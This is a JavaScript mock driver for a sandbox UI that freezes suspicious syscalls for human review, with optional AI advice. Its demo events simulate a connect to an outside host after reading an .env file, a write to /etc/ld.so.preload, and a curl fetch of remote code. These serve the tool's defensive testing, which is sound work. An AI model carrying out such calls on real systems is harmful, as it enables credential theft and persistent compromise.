// Mock driver. Enable with ?mock — runs a two-session demo end to end with
// no daemon, feeding the same ingest path as real SSE frames.
//
// This exists so the UI is never blocked on the kernel work. It must stay
// faithful to the contract: if the mock is more forgiving than the real
// daemon, integration fails late. In particular `ts` is unix SECONDS and
// `args` is an array of pre-decoded display strings, exactly as specified.
//
// notif_ids are FIXED, not drawn from a counter. A halt is identified by its
// notif_id, so starting the mock twice must look like the daemon's reconnect
// replay — the same halts arriving again, deduped — and not like a second set
// of frozen calls. A counter would mint new ids and manufacture ghosts.

const secs = () => Math.floor(Date.now() / 1000);

const S1 = 's_01';
const S2 = 's_02';

/** Advice the mock daemon would return for each halt, keyed by notif_id. */
const ADVICE = {
  90422:
    'The session read /app/.env and is now connecting to a host that appears in ' +
    'no lockfile. That sequence is consistent with credential exfiltration, and ' +
    'the policy states this program opens no sockets.',
  90501:
    'Writing outside the declared build tree. Nothing in the policy covers /etc, ' +
    'and ld.so.preload is loaded into every process that starts afterwards.',
  90502: null
};

/** Cleanup for the mock currently running, if any. */
let live = null;

export function startMock(ingest, { degraded = false } = {}) {
  // A second start replaces the first rather than racing it. Without this a
  // remount (hot reload, a re-run effect) leaves two sets of timers firing.
  if (live) live();

  const timers = [];
  const at = (ms, fn) => timers.push(setTimeout(fn, ms));

  ingest({
    type: 'session_started', session_id: S1,
    root_pid: 4821, argv: ['npm', 'install', 'left-pad'], ts: secs()
  });

  // Beat 1: the exfil attempt freezes. Until this lands the feed is empty,
  // which is the healthy state.
  at(3500, () => ingest({
    type: 'halt', session_id: S1, notif_id: 90422,
    pid: 4830, syscall: 'connect',
    args: ['fd=7', '203.0.113.9:443'],
    reason: 'outbound network is not expected', ts: secs()
  }));

  // Beat 2: a second session opens while the first is still frozen, so the
  // two tabs carry independent pending sets.
  at(6000, () => ingest({
    type: 'session_started', session_id: S2,
    root_pid: 5102, argv: ['/usr/bin/python3', 'build.py'], ts: secs()
  }));

  // Beat 3: two threads of the same target freeze at once.
  //
  // Concurrently pending halts always carry DIFFERENT pids: seccomp reports
  // the thread id, and a frozen thread cannot issue a second syscall while it
  // is frozen. One pid can appear twice only in sequence, never at once.
  at(8200, () => ingest({
    type: 'halt', session_id: S2, notif_id: 90501,
    pid: 5119, syscall: 'openat',
    args: ['dirfd=AT_FDCWD', '/etc/ld.so.preload', 'O_WRONLY|O_CREAT'],
    reason: 'writes are confined to the build tree', ts: secs()
  }));

  at(9400, () => ingest({
    type: 'halt', session_id: S2, notif_id: 90502,
    pid: 5124, syscall: 'execve',
    args: ['/usr/bin/curl', '["curl","-sL","https://get.example.sh"]'],
    reason: 'only the declared toolchain should exec', ts: secs()
  }));

  live = () => { timers.forEach(clearTimeout); live = null; };
  return live;
}

/** Mock POST /api/verdict, including the broadcast that every tab converges on. */
export function mockVerdict(ingest, halt, verdict, human_reason) {
  ingest({
    type: 'resolved', session_id: halt.session_id, notif_id: halt.notif_id,
    verdict,
    human_reason: (human_reason ?? '').trim() || null,
    ai_reason: halt.ai_reason ?? null,
    ts: secs()
  });

  // A denied connect kills the demo target shortly after.
  if (verdict === 'deny' && halt.syscall === 'connect') {
    setTimeout(() => ingest({
      type: 'session_ended', session_id: halt.session_id, exit: 137, ts: secs()
    }), 900);
  }
}

/**
 * Mock POST /api/analyze. Non-terminal: advice arrives on the stream a beat
 * later and the halt stays frozen throughout.
 */
export function mockAnalyze(ingest, halt, { degraded = false } = {}) {
  if (degraded) return;   // advice never returns; the human decides alone
  setTimeout(() => ingest({
    type: 'advice', session_id: halt.session_id, notif_id: halt.notif_id,
    ai_reason: ADVICE[halt.notif_id]
      ?? 'No prior halt in this session bears on the call. Judge it on the arguments alone.',
    ts: secs()
  }), 1100);
}
